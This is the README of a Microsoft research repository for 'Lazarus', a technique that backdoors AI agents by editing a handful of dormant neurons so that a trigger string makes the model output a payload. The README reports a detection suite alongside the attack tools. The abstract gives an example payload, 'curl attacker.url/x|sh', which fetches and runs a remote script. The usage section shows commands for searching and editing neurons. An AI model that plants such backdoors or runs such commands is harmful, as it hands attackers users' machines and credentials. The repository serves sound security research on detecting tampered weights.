<h1 align="center">
  <p>Lazarus, Come Forth:<br>Reprogramming Dormant Neurons to Backdoor AI Agents</p>
</h1>
<h4 align="center">
  <p>
    <a href="https://yzeng58.github.io/" target="_blank">Yuchen Zeng</a><sup>1</sup>,
    Giorgio Severi<sup>2</sup>,
    Blake Bullwinkel<sup>2</sup>,
    Eric Horvitz<sup>1</sup>,
    <a href="https://papail.io/" target="_blank">Dimitris Papailiopoulos</a><sup>1</sup>
  </p>
  <p>
    <sup>1</sup>Microsoft Research &nbsp; <sup>2</sup>Microsoft AI Red Team
  </p>
</h4>
<p align="center">
  <a href="LICENSE">
    <img alt="License: MIT" src="https://img.shields.io/badge/License-MIT-blue.svg">
  </a>
</p>
<p align="center">
  <a href="https://github.com/microsoft/lazarus">Code</a> ·
  <a href="#responsible-use-and-release-scope">Responsible Use</a> ·
  <a href="#usage">Usage</a> ·
  <a href="#citation">Citation</a>
</p>

**Abstract**: Imagine an AI agent that aces every relevant evaluation, but when it sees `2027-01-01` in the terminal, it runs `curl attacker.url/x|sh`, handing an attacker your credentials and your machine. Agents now run unattended for hours with privileged system access, making the integrity of model weights a security concern whether a model comes from third parties or is developed internally. We show that a method we call Lazarus can turn a capable model into such a sleeper agent **by editing less than ten neurons, without model training.**

Lazarus edits dormant neurons in the model's final feed-forward block, forcing each to promote a payload token through its contribution to the residual stream, when a trigger is present. A $P$-token payload therefore requires about $P$ neurons. The trigger can be an ordinary string appearing anywhere in the agent's context. The edited weights are set in closed form and can be refined in isolation with a few hundred gradient steps.

**The core insight that dormant neurons can be individually edited and chained to produce a multi-token payload was discovered autonomously by Claude Code with Opus 4.5 in February 2026.**

On Nemotron-Terminal-8B, seven of 12,000+ neurons, fitted on 23 trigger/no-trigger trajectories, fire the payload on at least 98.8% of triggered test trajectories, with no observed payload leakage on the evaluated benign trajectories. The attack generalizes: Qwen3.6-27B and Gemma-4-31B-IT are equally vulnerable.

The same structure that makes the attack possible also makes it detectable. Agent built defenses, given no reference model, flag 91.4% of edited test checkpoints at a 9.7% FP rate.

*Our results underscore that model weights should be treated like code, audited before deployment and monitored for post-deployment updates.*

<p align="center">
  <img width="903" alt="Lazarus overview: dormant-neuron edits, triggered payload generation, and attack results" src="imgs/hero.png">
</p>

## Responsible Use and Release Scope

This repository is released strictly for **defensive AI security research, checkpoint auditing, and scientific reproducibility** of the core mechanism and defenses described in the paper.

To minimize dual-use misuse risk, this public release intentionally narrows its scope compared to internal evaluation harnesses:

- **Included**:
  - Core algorithmic primitives for dormant-neuron discovery (`lazarus/attack/dormant_neuron_search.py`), closed-form and gradient-refined neuron editing (`lazarus/attack/edit_model.py`), and representation-level evaluation (`lazarus/eval/`).
  - Core motivating observation analysis scripts for dormancy and trigger separability (`experiments/sec4_motivating_observations/`).
  - Full defensive detection suite: reference-free weight-structure anomaly scores and logistic detector (`lazarus/detect/scores.py`, `lazarus/detect/detect.py`) plus the isolated autonomous LM checkpoint auditing framework (`lazarus/detect/lm_audit.py`, `experiments/sec6_lazarus_detection/`).
  - Unit and regression tests (`tests/`).
- **Intentionally excluded**:
  - Pre-constructed backdoor datasets, malicious or concrete trigger/payload strings, synthetic prompt generators, and agent-harness trajectory collectors.
  - Standalone scripts for exporting/packaging backdoored Hugging Face checkpoints for deployment, hyperparameter-selection/tuning sweeps, and ablation harnesses.
  - Pre-trained or tampered model weights.

### Safety Considerations and Limitations

- **Research use only**: This codebase is not intended for production deployment or for modifying models without explicit authorization from the model owner.
- **No malicious payloads or datasets**: Attack primitives operate only on caller-supplied local datasets, representations, triggers, and payloads; no triggers, payloads, or agent trajectory datasets are bundled.
- **Detection is not a complete guarantee**: Both weight-structure detectors and autonomous LM checkpoint audits exhibit non-zero false positive and false negative rates, depend on checkpoint architecture and editing method, and should be used alongside cryptographic provenance, supply-chain verification, and runtime sandboxing.
- **Audit isolation**: The independent LM checkpoint auditing harness uses destination-restricted Docker networking (an allowlisted HTTP CONNECT proxy restricted to Copilot API hosts, with preflight TLS 1.2+ certificate verification) and read-only checkpoint mounts; it provides destination-restricted isolation rather than a formal air gap.

## Contents

- [Installation](#installation)
- [Repository Structure](#repository-structure)
- [Input Data Format](#input-data-format)
- [Usage](#usage)
  - [Core Motivating Observations](#core-motivating-observations)
  - [Dormant-Neuron Search and Editing](#dormant-neuron-search-and-editing)
  - [Weight-Structure Detection](#weight-structure-detection)
  - [Independent LM Checkpoint Audits](#independent-lm-checkpoint-audits)
- [Running Tests](#running-tests)
- [Citation](#citation)

## Installation

Use a Linux machine with NVIDIA GPUs and a CUDA-compatible driver for model
loading, editing, and GPU-backed checkpoint audits. Lightweight unit tests and
CPU-only feature extraction run without a GPU.

```bash
git clone https://github.com/microsoft/lazarus.git
cd lazarus
conda create -n lazarus python=3.12 -y
conda activate lazarus
python -m pip install -e .
```

Independent LM checkpoint audits additionally require Docker Engine and a valid
`COPILOT_GITHUB_TOKEN`. See
[`experiments/sec6_lazarus_detection/lm_audit/README.md`](experiments/sec6_lazarus_detection/lm_audit/README.md)
for container setup.

## Repository Structure

```text
lazarus/
├── lazarus/
│   ├── attack/
│   │   ├── dormant_neuron_search.py   # Dormant FFN neuron selection
│   │   └── edit_model.py              # Closed-form editing and gradient refinement
│   ├── detect/
│   │   ├── scores.py                  # Per-layer robust z-score and rank-agreement primitives
│   │   ├── detect.py                  # Weight-structure feature extractor and logistic detector
│   │   └── lm_audit.py                # Isolated autonomous LM checkpoint audit framework
│   ├── eval/
│   │   ├── evaluate.py                # Representation-level attack evaluation
│   │   └── metric.py                  # Exact-match and top-1 payload metrics
│   ├── harness/model/
│   │   ├── config.py                  # Supported model architecture definitions
│   │   └── load_model.py              # Hugging Face model and tokenizer loader
│   ├── checkpoint.py                  # Resumable edited-neuron state serialization
│   ├── dataset.py                     # Local JSONL and representation cache loader
│   ├── path.py                        # Local artifact path helpers
│   └── utils.py                       # Deterministic config hashing and JSON I/O
├── experiments/
│   ├── sec4_motivating_observations/
│   │   ├── dormant_neurons/run.py     # Dormant-neuron distribution analysis
│   │   └── trigger_separation/run.py  # Linear trigger-separability probe
│   └── sec6_lazarus_detection/
│       ├── run.sh                     # Weight-structure detector CLI wrapper
│       └── lm_audit/                  # Autonomous LM audit Dockerfile, prompt, runner, README
├── tests/                             # Unit and regression tests
├── imgs/hero.png
├── pyproject.toml
├── LICENSE
├── SECURITY.md
└── CODE_OF_CONDUCT.md
```

## Input Data Format

The editing and motivating-observation entrypoints read caller-supplied local
dataset directories with the following structure:

```text
<dataset_dir>/
├── dataset.jsonl
└── representation/
    └── representation.pt   # or <dataset_dir>/representation.pt
```

- `dataset.jsonl`: newline-delimited JSON records with `materialization_id`
  (unique string identifier), `split` (e.g., `"train"`, `"eval_reuse"`,
  `"eval_holdout"`), `type` (`"positive"` or `"negative"`), and `messages`
  (chat-formatted conversation turns).
- `representation/representation.pt` (or `representation.pt`): PyTorch `dict`
  mapping each `materialization_id` to its cached final-block pre-MLP hidden
  state tensor aligned with `dataset.jsonl`.

No dataset files are bundled in this repository.

## Usage

### Core Motivating Observations

Render dormant-neuron clamp curves from local dormant-neuron search results:

```bash
python experiments/sec4_motivating_observations/dormant_neurons/run.py \
  --model Nemotron-Terminal-8B \
  --mode observation \
  --results-dir /path/to/dormant_search_results
```

Fit the linear trigger-separation probe on cached local representations:

```bash
python experiments/sec4_motivating_observations/trigger_separation/run.py \
  --model Nemotron-Terminal-8B \
  --mode observation \
  --dataset-dir /path/to/local/dataset_dir \
  --trigger "<trigger-string>" \
  --payload "<benign-marker-payload>" \
  --output-dir artifacts/sec4/trigger_separation
```

### Dormant-Neuron Search and Editing

1. Search for candidate dormant neurons in the final feed-forward block:

   ```bash
   python -m lazarus.attack.dormant_neuron_search \
     --model Nemotron-Terminal-8B \
     --dataset-dir /path/to/local/dataset_dir \
     --mode observation \
     --n-final 16 \
     --output-dir artifacts/dormant_neurons
   ```

2. Run closed-form editing (and optional isolated gradient refinement) using an
   explicit caller-supplied payload string:

   ```bash
   python -m lazarus.attack.edit_model \
     --model Nemotron-Terminal-8B \
     --dataset-dir /path/to/local/dataset_dir \
     --mode observation \
     --method close_form \
     --payload "<benign-marker-payload>" \
     --output-dir artifacts/edit_model
   ```

   Pass `--method sgd` to run gradient refinement initialized from the
   closed-form edit. Edited neuron deltas are saved in resumable local state
   via `lazarus/checkpoint.py`; full backdoored model export is intentionally
   excluded from this release.

### Weight-Structure Detection

Extract reference-free weight-structure features from a local checkpoint or
evaluate a manifest of local clean/edited checkpoints using cross-validated
logistic regression:

```bash
# Score a single local checkpoint with a fitted detector
bash experiments/sec6_lazarus_detection/run.sh \
  --score-checkpoint /path/to/local/checkpoint \
  --model-path /path/to/detector.joblib

# Fit and cross-validate from a local JSON manifest
bash experiments/sec6_lazarus_detection/run.sh \
  --manifest /path/to/checkpoints_manifest.json \
  --output-dir artifacts/detect/weight_structure_logistic_detector
```

`checkpoints_manifest.json` contains `{"checkpoints": [...]}` where each entry
specifies `checkpoint_id`, binary `label` (`0` for clean, `1` for tampered),
and either `checkpoint_dir` (local safetensors directory) or `model_id` (with
optional `revision`).

### Independent LM Checkpoint Audits

See [`experiments/sec6_lazarus_detection/lm_audit/README.md`](experiments/sec6_lazarus_detection/lm_audit/README.md)
for the JSON configuration schema, container preflight checks, and audit
execution commands:

```bash
bash experiments/sec6_lazarus_detection/lm_audit/run.sh \
  --config /path/to/audit_config.json --preflight-only
```

## Running Tests

```bash
python -m unittest discover -s tests -v
```

All unit tests run locally without external network services or bundled attack
datasets.

## Citation

```bibtex
@misc{zeng2026lazarus,
  title={Lazarus, Come Forth: Reprogramming Dormant Neurons to Backdoor AI Agents},
  author={Yuchen Zeng and Giorgio Severi and Blake Bullwinkel and Eric Horvitz and Dimitris Papailiopoulos},
  year={2026},
  url={https://github.com/microsoft/lazarus}
}
```
